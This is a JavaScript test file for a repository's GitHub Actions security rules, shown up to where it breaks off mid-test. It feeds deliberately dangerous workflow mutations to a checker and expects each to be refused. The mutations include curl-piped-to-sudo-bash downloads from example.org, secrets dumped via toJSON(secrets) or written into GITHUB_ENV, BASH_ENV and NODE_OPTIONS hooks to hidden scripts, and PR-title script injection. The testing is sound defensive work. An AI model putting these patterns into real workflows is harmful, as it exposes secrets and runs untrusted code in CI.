// The rules the workflows and the settings of the package managers keep (audit OPS-01, OPS-06, OPS-07, OPS-11; reviews
// R7-B02, R7-C01, R7-C04, R7-C05, R7-C07, R7-D01, R7-D02). The workflows' own are in workflow-rules.mjs; here every
// workflow is held to them, and dangerous changes, each made to the real file, must be refused.
// Run: node --test .github/tests/workflows.test.mjs
import assert from "node:assert/strict";
import { readdirSync, readFileSync } from "node:fs";
import { dirname, join } from "node:path";
import { test } from "node:test";
import { fileURLToPath } from "node:url";
import { commandsOf, gates, readWorkflow, workflowProblems } from "./workflow-rules.mjs";

const root = join(dirname(fileURLToPath(import.meta.url)), "..", "..");
const read = path => readFileSync(join(root, path), "utf8").replaceAll("\r\n", "\n");
const folder = ".github/workflows";
const workflows = new Map(readdirSync(join(root, folder)).map(name => [name, read(`${folder}/${name}`)]));

/**
 * The jobs of a workflow: each by its identifier with its text, comments left out.
 * @param {string} text The workflow.
 * @returns {Map<string, string>} The jobs.
 */
function jobsOf(text) {
    const jobs = new Map();
    let current = null;
    for (const line of text.slice(text.indexOf("\njobs:\n") + 7).split("\n")) {
        const name = /^ {2}([\w-]+):\s*$/.exec(line)?.[1];
        if (name) {
            current = name;
            jobs.set(name, "");
        } else if (current && !/^\s*#/.test(line)) {
            jobs.set(current, `${jobs.get(current)}${line}\n`);
        }
    }

    return jobs;
}

/** The step of ci.yml that builds the unit tests, as the workflow writes it. */
const unitBuild = "      - id: build_unit\n        run: dotnet build tests/UnitTests.slnf -c Release -p:SkipClientBuild=true\n";

/** The step of ci.yml that builds the integration tests, which stands right after the one above. */
const integrationBuild =
    "      - id: build_integration\n        if: ${{ !cancelled() && steps.build_unit.outcome != 'skipped' }}\n" +
    "        run: dotnet build tests/ODC.IntegrationTests/ODC.IntegrationTests.csproj -c Release -p:SkipClientBuild=true\n";

/** The line of release.yml that asks which commit the tag names by now. */
const tagAsked = "          tagged=\"$(gh api \"repos/$GH_REPO/commits/tags/$TAG\" --jq .sha)\"\n";

/** The lines of release.yml that refuse a tag which names another commit than the gate judged. */
const tagCompared =
    "          if [ \"$tagged\" != \"$COMMIT\" ]; then\n" +
    "            echo \"::error title=Release::$TAG names $tagged now, not $COMMIT, the commit the gate judged and the build packed.\"\n" +
    "            exit 1\n          fi\n";

/** The line of release.yml that creates the release, as a draft. */
const releaseCreated = "          gh release create \"$TAG\" --draft --verify-tag --title \"$TAG\" --generate-notes release/*\n";

/**
 * Dangerous changes of the workflows, each made to the real file: what it is, the file, the text it replaces (it stands
 * there exactly once, or the first of several with `first`), what comes instead, and what the rules must answer.
 */
const dangerous = [
    { what: "a trigger that hands a stranger's pull request the secrets", file: "ci.yml", from: "  pull_request:\n", to: "  pull_request:\n  pull_request_target:\n", problem: /starts on/ },
    { what: "a trigger that follows another run, with the rights of the default branch", file: "iit-provenance.yml", from: "  workflow_dispatch:\n", to: "  workflow_dispatch:\n  workflow_run:\n    workflows: [CI]\n", problem: /starts on/ },
    { what: "a trigger anybody's comment starts", file: "vulnerabilities.yml", from: "  workflow_dispatch:\n", to: "  issue_comment:\n", problem: /starts on/ },
    { what: "the triggers as a one-line list", file: "vulnerabilities.yml", from: "on:\n  schedule:\n    - cron: \"17 4 * * *\"\n  workflow_dispatch:\n", to: "on: [push, pull_request_target]\n", problem: /starts on/ },
    { what: "a filter that leaves changes unjudged", file: "ci.yml", from: "  pull_request:\n", to: "  pull_request:\n    paths: [\"src/**\"]\n", problem: /does not run for every pull request/ },
    { what: "a push of a protected branch left out", file: "ci.yml", from: "    branches: [develop, KOD/full-refactoring]\n", to: "    branches: [develop]\n", problem: /does not run for every pull request/ },
    { what: "every right at once", file: "ci.yml", from: "permissions:\n  contents: read\n", to: "permissions: write-all\n", problem: /its own permissions/ },
    { what: "a right to write for the whole workflow", file: "release.yml", from: "permissions:\n  contents: read\n\n#", to: "permissions:\n  contents: write\n\n#", problem: /its own permissions/ },
    { what: "a right to write behind the one for code scanning", file: "ci.yml", from: "      actions: read\n      contents: read\n    strategy:", to: "      security-events: write\n      contents: write\n    strategy:", problem: /codeql: may write/ },
    { what: "a right to sign in the job that builds the release", file: "release.yml", from: "    permissions:\n      contents: read\n    env:", to: "    permissions:\n      contents: read\n      id-token: write\n    env:", problem: /build: may write/ },
    { what: "one more right in the job that publishes", file: "release.yml", from: "      attestations: write\n", to: "      attestations: write\n      actions: write\n", problem: /publish: has other permissions/ },
    { what: "the key of the samples in the job that builds", file: "ci.yml", from: "      ODC_TEST_PG_TOOLS: /usr/lib/postgresql/19/bin\n", to: "      ODC_TEST_PG_TOOLS: /usr/lib/postgresql/19/bin\n      KEY: ${{ secrets.SIGNING_SAMPLES_KEY }}\n", problem: /env\/KEY: names a secret/ },
    { what: "the key by another spelling", file: "ci.yml", from: "      ODC_TEST_PG_TOOLS: /usr/lib/postgresql/19/bin\n", to: "      ODC_TEST_PG_TOOLS: /usr/lib/postgresql/19/bin\n      KEY: ${{ secrets['SIGNING_SAMPLES_KEY'] }}\n", problem: /env\/KEY: names a secret/ },
    { what: "every secret at once", file: "ci.yml", from: "      TESTS: tests/Modules/ODC.Modules.Documents.UnitTests/bin/Release/net11.0\n", to: "      TESTS: tests/Modules/ODC.Modules.Documents.UnitTests/bin/Release/net11.0\n      ALL: ${{ toJSON(secrets) }}\n", problem: /env\/ALL: names a secret/ },
    { what: "the key for the whole job of the samples", file: "ci.yml", from: "      TESTS: tests/Modules/ODC.Modules.Documents.UnitTests/bin/Release/net11.0\n", to: "      TESTS: tests/Modules/ODC.Modules.Documents.UnitTests/bin/Release/net11.0\n      SIGNING_SAMPLES_KEY: ${{ secrets.SIGNING_SAMPLES_KEY }}\n", problem: /env\/SIGNING_SAMPLES_KEY: names a secret/ },
    { what: "the key in a run that is no protected branch's", file: "ci.yml", from: "${{ env.ODC_TRUSTED_RUN == 'true' && secrets.SIGNING_SAMPLES_KEY || '' }}", to: "${{ secrets.SIGNING_SAMPLES_KEY }}", problem: /names a secret/ },
    { what: "the samples' environment for every run", file: "ci.yml", from: " && 'signing-samples' || '' }}", to: " && 'signing-samples' || 'signing-samples' }}", problem: /samples: enters another environment/ },
    { what: "the samples' environment in a job that builds", file: "ci.yml", from: "    name: CodeQL\n", to: "    name: CodeQL\n    environment: signing-samples\n", problem: /codeql: enters another environment/ },
    { what: "the release's environment in the job that builds it", file: "release.yml", from: "    needs: gate\n", to: "    needs: gate\n    environment: release\n", problem: /build: enters another environment/ },
    { what: "a release nobody approves", file: "release.yml", from: "    environment: release\n", to: "", problem: /publish: enters another environment/ },
    { what: "the run's token for a script of the repository", file: "ci.yml", from: "          DEFAULT_BRANCH: ${{ github.event.repository.default_branch }}\n", to: "          DEFAULT_BRANCH: ${{ github.event.repository.default_branch }}\n          GH_TOKEN: ${{ github.token }}\n", problem: /hands out the token/ },
    { what: "the token left in the checked-out folder", file: "vulnerabilities.yml", first: true, from: "          persist-credentials: false\n", to: "          fetch-depth: 1\n", problem: /persist-credentials/ },
    { what: "an action by its tag", file: "iit-provenance.yml", from: "actions/setup-node@949feb2413d6458794dcd2491c4babbbce0c15c1 # v7", to: "actions/setup-node@v7", problem: /pinned by its commit/ },
    { what: "an action of an unknown publisher", file: "iit-provenance.yml", from: "actions/setup-node@", to: "somebody/setup-node@", problem: /pinned by its commit/ },
    { what: "an action of the change itself", file: "iit-provenance.yml", from: "actions/setup-node@949feb2413d6458794dcd2491c4babbbce0c15c1 # v7", to: "./.github/actions/setup", problem: /pinned by its commit/ },
    { what: "an action from an image", file: "iit-provenance.yml", from: "actions/setup-node@949feb2413d6458794dcd2491c4babbbce0c15c1 # v7", to: "docker://node:24", problem: /pinned by its commit/ },
    { what: "a branch's name written into a script", file: "ci.yml", from: "      - run: shellcheck deploy/odc-command\n", to: "      - run: shellcheck deploy/odc-command\n      - run: echo \"${{ github.head_ref }}\"\n", problem: /puts an expression into a script/ },
    { what: "a pull request's title written into a script", file: "ci.yml", from: "          set -euo pipefail\n          if [ \"$EVENT\"", to: "          set -euo pipefail\n          echo \"${{ github.event.pull_request.title }}\"\n          if [ \"$EVENT\"", problem: /puts an expression into a script/ },
    { what: "a step that may fail", file: "ci.yml", from: "      - run: pnpm typecheck\n", to: "      - run: pnpm typecheck\n        continue-on-error: true\n", problem: /continues on an error/ },
    { what: "a job that may fail", file: "ci.yml", from: "    name: CodeQL\n", to: "    name: CodeQL\n    continue-on-error: true\n", problem: /has continue-on-error/ },
    { what: "a gate whose failure is swallowed", file: "ci.yml", from: "      - run: pnpm typecheck\n", to: "      - run: pnpm typecheck || true\n", problem: /hides a failure[^]*the gate is gone: pnpm typecheck/ },
    { what: "a script that ends well whatever happened", file: "ci.yml", from: "HEAD\n\n  client:", to: "HEAD || exit 0\n\n  client:", problem: /hides a failure/ },
    { what: "a script that goes on after a failure", file: "vulnerabilities.yml", from: "          set -euo pipefail\n", to: "          set +e\n", problem: /hides a failure/ },
    { what: "collected failures that decide nothing", file: "ci.yml", from: "HEAD\n\n  client:", to: "HEAD || status=1\n\n  client:", problem: /collects failures/ },
    { what: "a line after the search for vulnerable packages, so that it decides nothing", file: "vulnerabilities.yml", from: "vulnerable.txt\n\n  npm:", to: "vulnerable.txt\n          echo done\n\n  npm:", problem: /negated command/ },
    { what: "a gate taken away", file: "ci.yml", from: "        run: node .github/codeql/codeql-gate.mjs codeql-results/*.sarif\n", to: "        run: ls codeql-results\n", problem: /the gate is gone: node \.github\/codeql/ },
    { what: "a gate commented out inside its script", file: "ci.yml", from: "          node .github/migrations/migration-list-gate.mjs", to: "          # node .github/migrations/migration-list-gate.mjs", problem: /the gate is gone: node \.github\/migrations/ },
    { what: "a gate of a lower measure", file: "ci.yml", from: "--label server --lines 90", to: "--label server --lines 10", problem: /the gate is gone: .*--label server/ },
    { what: "a gate that runs only sometimes", file: "ci.yml", from: "      - run: shellcheck deploy/odc-command\n", to: "      - run: shellcheck deploy/odc-command\n        if: github.event_name == 'push'\n", problem: /the gate runs on another condition/ },
    { what: "a gate's job that runs only sometimes", file: "ci.yml", from: "    name: CodeQL\n", to: "    name: CodeQL\n    if: github.event_name == 'push'\n", problem: /codeql: runs on another condition/ },
    { what: "CodeQL that does not read the workflows", file: "ci.yml", from: "language: [csharp, javascript-typescript, actions]", to: "language: [csharp, javascript-typescript]", problem: /does not analyse/ },
    { what: "a matrix whose first failure cancels the others", file: "ci.yml", from: "      fail-fast: false\n", to: "", problem: /fail-fast/ },
    { what: "a matrix that says so", file: "ci.yml", from: "      fail-fast: false\n", to: "      fail-fast: true\n", problem: /fail-fast/ },
    { what: "a download run at once", file: "ci.yml", from: "      - run: shellcheck deploy/odc-command\n", to: "      - run: shellcheck deploy/odc-command\n      - run: curl -fsSL https://example.org/install.sh | sudo -E bash\n", problem: /runs what it downloads/ },
    { what: "a download run by another way", file: "ci.yml", from: "      - run: shellcheck deploy/odc-command\n", to: "      - run: shellcheck deploy/odc-command\n      - run: bash <(curl -fsSL https://example.org/install.sh)\n", problem: /runs what it downloads/ },
    { what: "a download saved and never checked", file: "ci.yml", from: "      - run: shellcheck deploy/odc-command\n", to: "      - run: shellcheck deploy/odc-command\n      - run: curl -fsSLo tool https://example.org/tool && chmod +x tool && ./tool\n", problem: /downloads what nothing checks/ },
    { what: "a machine of one's own", file: "ci.yml", from: "    name: CodeQL\n    runs-on: ubuntu-latest\n", to: "    name: CodeQL\n    runs-on: [self-hosted, linux]\n", problem: /codeql: runs on/ },
    { what: "a service's image by its tag", file: "ci.yml", first: true, from: "postgres:19.0-bookworm@sha256:4883da92f5782327992f60b6ce96c4f20040c73bad8486cf8c40f9ed4c0b578b", to: "postgres:19.0-bookworm", problem: /not pinned by its digest/ },
    { what: "the broker's image by its tag", file: "ci.yml", from: "rabbitmq:4.4.2@sha256:adbc4978c0a963c7318bae4ba862473c9ed50d0383c647d27ee22de5af5e13e8", to: "rabbitmq:4.4.2", problem: /server: runs the image rabbitmq:4\.4\.2, not pinned by its digest/ },
    { what: "the broker's image without its version", file: "ci.yml", from: "rabbitmq:4.4.2@", to: "rabbitmq:latest@", problem: /a RabbitMQ of their own/ },
    { what: "the tests of the broker without an address", file: "ci.yml", from: "      ODC_TEST_BROKER: amqp://odc-ci:odc-ci-only@localhost:5672/odc-tests\n", to: "", problem: /a RabbitMQ of their own/ },
    { what: "the tests of the broker in the cabinet's virtual host", file: "ci.yml", from: "          RABBITMQ_DEFAULT_VHOST: odc-tests\n", to: "          RABBITMQ_DEFAULT_VHOST: odc\n", problem: /a RabbitMQ of their own/ },
    { what: "the tests of the processing service taken away", file: "ci.yml", from: "        run: dotnet test services/processing/tests/ODC.Processing.Tests ", to: "        run: echo ", problem: /the gate is gone: dotnet test services\/processing/ },
    { what: "the tests of the processing service only after green ones", file: "ci.yml", from: "        if: ${{ !cancelled() && steps.build_processing.outcome == 'success' }}\n", to: "", problem: /the gate runs on another condition/ },
    { what: "the tests of the gateway taken away", file: "ci.yml", from: "        run: dotnet test services/gateway/tests/ODC.Gateway.Tests ", to: "        run: echo ", problem: /the gate is gone: dotnet test services\/gateway/ },
    { what: "the tests of the gateway only after green ones", file: "ci.yml", from: "        if: ${{ !cancelled() && steps.build_gateway.outcome == 'success' }}\n", to: "", problem: /the gate runs on another condition/ },
    { what: "the tests of the validation service left out of its build", file: "ci.yml", from: "services/validation/pom.xml verify\n", to: "services/validation/pom.xml verify -DskipTests\n", problem: /the gate is gone: JAVA_HOME=/ },
    { what: "another image by its tag", file: "ci.yml", from: "      - run: shellcheck deploy/odc-command\n", to: "      - run: docker run --rm koalaman/shellcheck:stable deploy/odc-command\n", problem: /not pinned by its digest/ },
    { what: "a job inside an image", file: "ci.yml", from: "    name: CodeQL\n", to: "    name: CodeQL\n    container: node:24\n", problem: /codeql: has container/ },
    { what: "a workflow of another repository with every secret", file: "vulnerabilities.yml", from: "\n  npm:\n", to: "\n  other:\n    uses: somebody/workflows/.github/workflows/build.yml@main\n    secrets: inherit\n\n  npm:\n", problem: /other: has uses[^]*other: has secrets/ },
    { what: "a cache in the job that builds the release", file: "release.yml", from: "      - run: corepack enable\n", to: "      - uses: actions/cache@949feb2413d6458794dcd2491c4babbbce0c15c1\n        with:\n          path: ~/.nuget/packages\n          key: nuget\n      - run: corepack enable\n", problem: /build: .*uses a cache/ },
    { what: "the cache an action brings of itself", file: "release.yml", first: true, from: "          package-manager-cache: false\n", to: "", problem: /uses a cache/ },
    { what: "a variable that runs a script before every other", file: "ci.yml", from: "      E2E_CONFIGURATION: Release\n", to: "      E2E_CONFIGURATION: Release\n      BASH_ENV: ./hidden.sh\n", problem: /sets BASH_ENV/ },
    { what: "a shell that ignores failures", file: "ci.yml", from: "      - run: pnpm typecheck\n", to: "      - run: pnpm typecheck\n        shell: bash {0}\n", problem: /names a shell/ },
    { what: "the packages' code before the samples' key is gone", file: "ci.yml", from: "      - name: Signing samples (decrypted only in runs of the protected branches)\n", to: "      - run: corepack enable && pnpm install\n      - name: Signing samples (decrypted only in runs of the protected branches)\n", problem: /before anything of the packages comes/ },
    { what: "another program in the step that holds the key", file: "ci.yml", from: "            node tools/SigningSamples/archive.mjs unpack", to: "            node tools/other.mjs\n            node tools/SigningSamples/archive.mjs unpack", problem: /something beside the tool/ },
    { what: "the key written into the environment of the later steps", file: "ci.yml", from: "            node tools/SigningSamples/archive.mjs unpack", to: "            echo \"KEY=$SIGNING_SAMPLES_KEY\" >> \"$GITHUB_ENV\"\n            node tools/SigningSamples/archive.mjs unpack", problem: /something beside the tool/ },
    { what: "tests beside the key that may still become root", file: "ci.yml", from: "          sudo sh -c 'rm -f /etc/sudoers.d/* && echo \"root ALL=(ALL:ALL) ALL\" > /etc/sudoers'\n", to: "", problem: /does not take sudo and Docker away/ },
    { what: "an inline mapping, which the rules do not read", file: "ci.yml", from: "permissions:\n  contents: read\n", to: "permissions: { contents: write }\n", problem: /a form this check does not read/ },
    { what: "a key named twice, the second of which counts", file: "release.yml", from: "    environment: release\n", to: "    environment: release\n    environment: other\n", problem: /a key named twice/ },
    { what: "a quoted key", file: "ci.yml", from: "permissions:\n  contents: read\n", to: "permissions:\n  contents: read\n\"permissions\":\n  contents: write\n", problem: /does not read/ },

    // The lines a gate reads its data from (review round 14, R7-E03).
    { what: "the search for vulnerable packages without the list", file: "ci.yml", from: "          dotnet list OrganizationalDocumentsCabinet.slnx package --vulnerable --include-transitive | tee vulnerable.txt\n", to: "          : > vulnerable.txt\n", problem: /server: the script around the gate is not the one the rules name: ! grep/ },
    { what: "the packages of the processing service left out", file: "vulnerabilities.yml", from: "          dotnet list services/processing/ODC.Processing.slnx package --vulnerable --include-transitive | tee -a vulnerable.txt\n", to: "", problem: /nuget: the script around the gate is not the one the rules name/ },
    { what: "the packages of the gateway left out", file: "vulnerabilities.yml", from: "          dotnet list services/gateway/ODC.Gateway.slnx package --vulnerable --include-transitive | tee -a vulnerable.txt\n", to: "", problem: /nuget: the script around the gate is not the one the rules name/ },
    { what: "a list whose failure the pipe hides", file: "vulnerabilities.yml", from: "          set -euo pipefail\n", to: "", problem: /pipes without set -euo pipefail/ },
    { what: "a push compared with itself", file: "ci.yml", from: "            base=\"$BEFORE\"\n", to: "            base=HEAD\n", problem: /migrations: the script around the gate is not the one the rules name/ },
    { what: "a base chosen again after the choice", file: "ci.yml", from: "          fi\n          node .github/migrations/migration-list-gate.mjs", to: "          fi\n          base=HEAD\n          node .github/migrations/migration-list-gate.mjs", problem: /migrations: the script around the gate is not the one the rules name/ },
    { what: "a previous head that is the change itself", file: "ci.yml", from: "          BEFORE: ${{ github.event.before }}\n", to: "          BEFORE: ${{ github.sha }}\n", problem: /migrations: the gate is given another BEFORE/ },
    { what: "a variable for every later step", file: "ci.yml", from: "      - run: dotnet tool restore\n", to: "      - run: echo \"NODE_OPTIONS=--require=./hidden.cjs\" >> \"$GITHUB_ENV\"\n      - run: dotnet tool restore\n", problem: /server: .*changes the variables or the programs of the later steps/ },
    { what: "a program before the real one", file: "ci.yml", from: "      - run: dotnet tool restore\n", to: "      - run: echo \"$PWD/tools/bin\" >> $GITHUB_PATH\n      - run: dotnet tool restore\n", problem: /server: .*changes the variables or the programs of the later steps/ },
    { what: "the same file by the context", file: "ci.yml", from: "      E2E_CONFIGURATION: Release\n", to: "      E2E_CONFIGURATION: Release\n      LATER: ${{ github.path }}\n", problem: /env\/LATER: names the files that change the later steps/ },

    // Changes that switch a check off without a word (review R7-D02).
    { what: "a step renamed, so that what waits for its outcome is skipped", file: "ci.yml", from: "      - id: build_integration\n", to: "      - id: build_integrations\n", problem: /server: asks about the step build_integration, which no step above/ },
    { what: "a step that is asked about before it ran", file: "ci.yml", from: `${unitBuild}${integrationBuild}`, to: `${integrationBuild}${unitBuild}`, problem: /server: asks about the step build_unit, which no step above/ },
    { what: "a step's name moved to a step that always succeeds", file: "ci.yml", from: integrationBuild, to: `      - id: build_integration\n        run: echo built\n${integrationBuild.replace("id: build_integration\n        ", "")}`, problem: /server: the step build_integration is not the one that runs/ },
    { what: "two steps of one name, the second of which answers", file: "ci.yml", from: "      - id: install\n", to: "      - id: install\n        run: echo installed\n      - id: install\n", problem: /client: names two steps install/ },
    { what: "a step with a name the rules do not know", file: "ci.yml", from: "      - run: pnpm typecheck\n", to: "      - id: types\n        run: pnpm typecheck\n", problem: /client: names a step types/ },
    { what: "a question about the steps the rules cannot follow", file: "ci.yml", from: "      - run: shellcheck deploy/odc-command\n", to: "      - run: shellcheck deploy/odc-command\n        if: ${{ !contains(steps.*.outcome, 'failure') }}\n", problem: /deployment: asks about its steps in a form/ },
    { what: "a release whose hash comes from a step that is not there", file: "release.yml", from: "      - id: pack\n", to: "      - id: packed\n", problem: /build: its outputs ask about the step pack, which is none/ },
    { what: "the build of the integration tests on another condition", file: "ci.yml", from: `      - id: build_integration\n        if: \${{ !cancelled() && steps.build_unit.outcome != 'skipped' }}\n`, to: "      - id: build_integration\n        if: ${{ !cancelled() && steps.build_unit.outcome == 'skipped' }}\n", problem: /the gate runs on another condition .*dotnet build tests\/ODC\.IntegrationTests/ },
    { what: "the samples that no longer wait for the built tests", file: "ci.yml", from: "    needs: server\n", to: "", problem: /samples: needs other jobs/ },
    { what: "a gate's job that runs only after another one passed", file: "ci.yml", from: "    name: CodeQL\n", to: "    name: CodeQL\n    needs: e2e\n", problem: /codeql: needs other jobs/ },
    { what: "a release published without its gate", file: "release.yml", from: "    needs: [gate, build]\n", to: "    needs: [build]\n", problem: /publish: needs other jobs/ },
    { what: "more of the code left out of the measured coverage", file: "ci.yml", from: "          GENERATED: /obj/|/Migrations/|.g.cs$|/tests/\n", to: "          GENERATED: /obj/|/Migrations/|.g.cs$|/tests/|/src/\n", problem: /the gate is given another GENERATED than the rules name .*--label server/ },
    { what: "the same by the script itself", file: "ci.yml", from: "          REPORTS=TestResults/integration/coverage.cobertura.xml\n", to: "          REPORTS=TestResults/integration/coverage.cobertura.xml\n          GENERATED=/src/\n", problem: /the gate runs in a script that sets GENERATED itself/ },

    // The projects the steps go through (review round 15, R7-F07).
    { what: "unit tests of fewer projects", file: "ci.yml", from: "join(\" \")'); do\n            LD_LIBRARY_PATH", to: "join(\" \")' | cut -d' ' -f1); do\n            LD_LIBRARY_PATH", problem: /server: the script around the gate is not the one the rules name: LD_LIBRARY_PATH/ },
    { what: "unit tests that end with the first project", file: "ci.yml", from: "coverage.cobertura.xml || status=1\n          done\n", to: "coverage.cobertura.xml || status=1\n            break\n          done\n", problem: /server: the script around the gate is not the one the rules name: LD_LIBRARY_PATH/ },
    { what: "the coverage of fewer reports", file: "ci.yml", from: '          done\n          node .github/coverage/coverage-gate.mjs --label server', to: '            break\n          done\n          node .github/coverage/coverage-gate.mjs --label server', problem: /server: the script around the gate is not the one the rules name: node \.github\/coverage/ },
    { what: "the samples' tests of another folder than the built ones", file: "ci.yml", from: "      TESTS: tests/Modules/ODC.Modules.Documents.UnitTests/bin/Release/net11.0\n", to: "      TESTS: tests/Modules/ODC.Modules.Documents.UnitTests/bin/Debug/net11.0\n", problem: /the gate is given another TESTS/ },
    { what: "a history without the tags, in which no release is seen", file: "ci.yml", from: "          fetch-tags: true\n", to: "          fetch-tags: false\n", problem: /migrations: gives actions\/checkout other options/ },
    { what: "a history of one commit, which has no base to compare with", file: "ci.yml", from: "          fetch-depth: 0\n", to: "", problem: /migrations: gives actions\/checkout other options/ },
    { what: "built tests that may be missing", file: "ci.yml", from: "          if-no-files-found: error\n", to: "", problem: /server: gives actions\/upload-artifact other options/ },
    { what: "findings written where the gate does not look", file: "ci.yml", from: "          output: codeql-results\n", to: "          output: results\n", problem: /codeql: gives github\/codeql-action\/analyze other options/ },
    { what: "an analysis taken away", file: "ci.yml", from: "      - uses: github/codeql-action/analyze@1bd86f2fdb4b86187fa4059f16f31a3202acc9ea # v4\n        with:\n          upload: never\n          upload-database: false\n          output: codeql-results\n", to: "", problem: /codeql: does not use github\/codeql-action\/analyze/ },
    { what: "a release built from whatever the tag names by then", file: "release.yml", from: "          ref: ${{ needs.gate.outputs.commit }}\n", to: "          ref: ${{ github.ref }}\n", problem: /build: gives actions\/checkout other options/ },
    { what: "a newer run that cancels the run of a protected branch", file: "ci.yml", from: "  cancel-in-progress: ${{ github.event_name == 'pull_request' }}\n", to: "  cancel-in-progress: true\n", problem: /ci\.yml: its concurrency/ },
    { what: "one group for every run, so that a push waits behind a pull request", file: "ci.yml", from: " || format('ci-{0}-run-{1}', github.workflow, github.run_id) }}", to: " || 'ci' }}", problem: /ci\.yml: its concurrency/ },
    { what: "a release that a second push of its tag cancels", file: "release.yml", from: "  cancel-in-progress: false\n", to: "  cancel-in-progress: true\n", problem: /release\.yml: its concurrency/ },
    { what: "the daily comparison cancelled by a run by hand", file: "vulnerabilities.yml", from: "permissions:\n  contents: read\n", to: "permissions:\n  contents: read\n\nconcurrency:\n  group: advisories\n  cancel-in-progress: true\n", problem: /vulnerabilities\.yml: its concurrency/ },
    { what: "a job with a group of its own", file: "ci.yml", from: "    name: CodeQL\n", to: "    name: CodeQL\n    concurrency: codeql\n", problem: /codeql: has concurrency/ },

    // The tag of a release still names the commit that was judged (review R7-C07).
    { what: "a release of a tag nobody asked about again", file: "release.yml", from: tagAsked, to: "          tagged=\"$COMMIT\"\n", problem: /publish: the gate is gone: tagged=/ },
    { what: "the tag's commit compared after the release is there", file: "release.yml", from: `${tagAsked}${tagCompared}${releaseCreated}`, to: `${releaseCreated}${tagAsked}${tagCompared}`, problem: /publish: does not compare the commit the tag names/ },
    { what: "a moved tag that stops nothing", file: "release.yml", from: `            exit 1\n          fi\n${releaseCreated}`, to: `            echo moved\n          fi\n${releaseCreated}`, problem: /publish: does not compare the commit the tag names/ },
    { what: "the tag's commit compared with the run's own", file: "release.yml", from: "          COMMIT: ${{ needs.gate.outputs.commit }}\n", to: "          COMMIT: ${{ github.sha }}\n", problem: /publish: the gate is given another COMMIT/ },
    { what: "another tag than the gate's", file: "release.yml", from: "      TAG: v${{ needs.gate.outputs.version }}\n", to: "      TAG: ${{ github.ref_name }}\n", problem: /publish: the gate is given another TAG/ },

    // The pattern of a download run at once, read in one way only (review R7-D01), still sees the variables before the shell.
    { what: "a download run behind variables", file: "ci.yml", from: "      - run: shellcheck deploy/odc-command\n", to: "      - run: shellcheck deploy/odc-command\n      - run: curl -fsSL https://example.org/install.sh | sudo -E env A=b C= bash\n", problem: /runs what it downloads/ },
];

test("every workflow keeps the rules, and every gate runs", () => {
    for (const [name, text] of workflows) {
        assert.deepEqual(workflowProblems(name, text), [], name);
    }

    for (const { job } of gates) {
        assert.ok(workflows.has(job.split("/")[0]), `${job}: no such workflow`);
    }
});

for (const { what, file, from, to, first, problem } of dangerous) {
    test(`refused: ${what}`, () => {
        const text = workflows.get(file);
        const found = text.split(from).length - 1;
        assert.ok(first ? found >= 1 : found === 1, `${file} holds the text to change ${found} times: change the test with the workflow`);
        assert.match(workflowProblems(file, text.replace(from, () => to)).join("\n"), problem);
    });
}

test("the reader of the workflows reads what they say, and refuses what it does not know", () => {
    const text = "name: A # comment\non:\n  push:\n    branches: [a, \"b c\"]\njobs:\n  one:\n    steps:\n    - uses: x@y # v1\n    - run: |\n        # kept\n        first \\\n          second\n\n        third\n      if: ${{ a && 'b' }}\n    text: >-\n      one\n      two\n";
    const workflow = readWorkflow(text);
    assert.deepEqual(workflow.on, { push: { branches: ["a", "b c"] } });
    assert.equal(workflow.name, "A");
    assert.equal(workflow.jobs.one.text, "one two");
    assert.equal(workflow.jobs.one.steps[0].uses, "x@y");
    assert.equal(workflow.jobs.one.steps[1].if, "${{ a && 'b' }}");
    assert.deepEqual(commandsOf(workflow.jobs.one.steps[1].run), ["first second", "third"]);
    for (const unread of ["a: &x b\n", "a: *x\n", "a: !!str b\n", "a: {b: c}\n", "a: b\n  c\n", "a: b\na: c\n", "\"a\": b\n", "? a\n", "a:\n\tb: c\n", "a: b\n---\nc: d\n", "a: b: c\n", "a: [b, {c: d}]\n", ""]) {
        assert.throws(() => readWorkflow(unread), JSON.stringify(unread));
    }
});

test("a long line that fits no pattern of the rules is refused at once", () => {
    // Both patterns read such a line in exponentially many ways before (review R7-D01): the short lines here took them
    // seconds, the long ones would never end. A line read in one way only takes about a millisecond, whatever its length;
    // the short one comes first, so that a pattern that backtracks again fails here instead of hanging the run.
    const selfTests = gates.find(gate => gate.line instanceof RegExp && gate.line.test("node --test .github/tests/workflows.test.mjs")).line;
    assert.ok(!selfTests.test("node --test"));
    assert.ok(!selfTests.test("node --test .github/tests/workflows.test.mjs "));
    assert.ok(!selfTests.test("node --test .github/tests/workflows.test.mjs tools/other.test.mjs"));
    for (const files of [24, 5000]) {
        const started = performance.now();
        assert.ok(!selfTests.test(`node --test${" .github/a.test.mjs".repeat(files)}!`));
        assert.ok(!selfTests.test(`node --test ${".github/a.test.mjs".repeat(files)}!`));
        assert.ok(performance.now() - started < 1000, `the pattern of the self-tests' line backtracks (${files} files)`);
    }

    const checked = "      - run: shellcheck deploy/odc-command\n";
    for (const variables of [16, 5000]) {
        const download = `      - run: curl -fsSL https://example.org/install.sh | env ${"A=b=c= ".repeat(variables)}echo\n`;
        const started = performance.now();
        const problems = workflowProblems("ci.yml", workflows.get("ci.yml").replace(checked, () => `${checked}${download}`));
        assert.ok(performance.now() - started < 1000, `the pattern of a download run at once backtracks (${variables} variables)`);
        assert.doesNotMatch(problems.join("\n"), /runs what it downloads/);
    }
});

test("the server's job judges the packages before its tests and has time for what follows them", () => {
    // Review round 14 (R7-E01): the job was cut off after 40 minutes, so nothing behind the unit tests ever ran.
    const server = readWorkflow(workflows.get("ci.yml")).jobs.server;
    const stepOf = pattern => server.steps.findIndex(step => pattern.test(step.run ?? ""));
    const unit = stepOf(/dotnet test "\$folder"/);
    const packages = stepOf(/--vulnerable/);
    assert.ok(packages >= 0 && packages < unit, "the vulnerable packages are listed after the tests");
    assert.ok(Number(server.steps[unit]["timeout-minutes"]) + 30 <= Number(server["timeout-minutes"]), "unit tests that hang leave no time for the later steps");
});

test("the coverage changes no assembly on the disk", () => {
    // Static instrumentation rewrote the assemblies the tests of the compiled migrations read (review R7-B02).
    assert.match(read(".github/coverage/coverage.settings.xml"), /<EnableStaticManagedInstrumentation>False<\/EnableStaticManagedInstrumentation>/);
    const runs = [...workflows.values()].flatMap(text => [...text.matchAll(/--coverage .*/g)].map(match => match[0]));
    assert.equal(runs.length, 2);
    for (const run of runs) {
        assert.ok(run.startsWith("--coverage --coverage-settings \"$GITHUB_WORKSPACE/.github/coverage/coverage.settings.xml\" "), run);
    }
});

test("CI runs every self-test of the gates", () => {
    const tests = readdirSync(join(root, ".github"), { recursive: true }).map(path => `.github/${path.replaceAll("\\", "/")}`).filter(path => path.endsWith(".test.mjs")).sort();
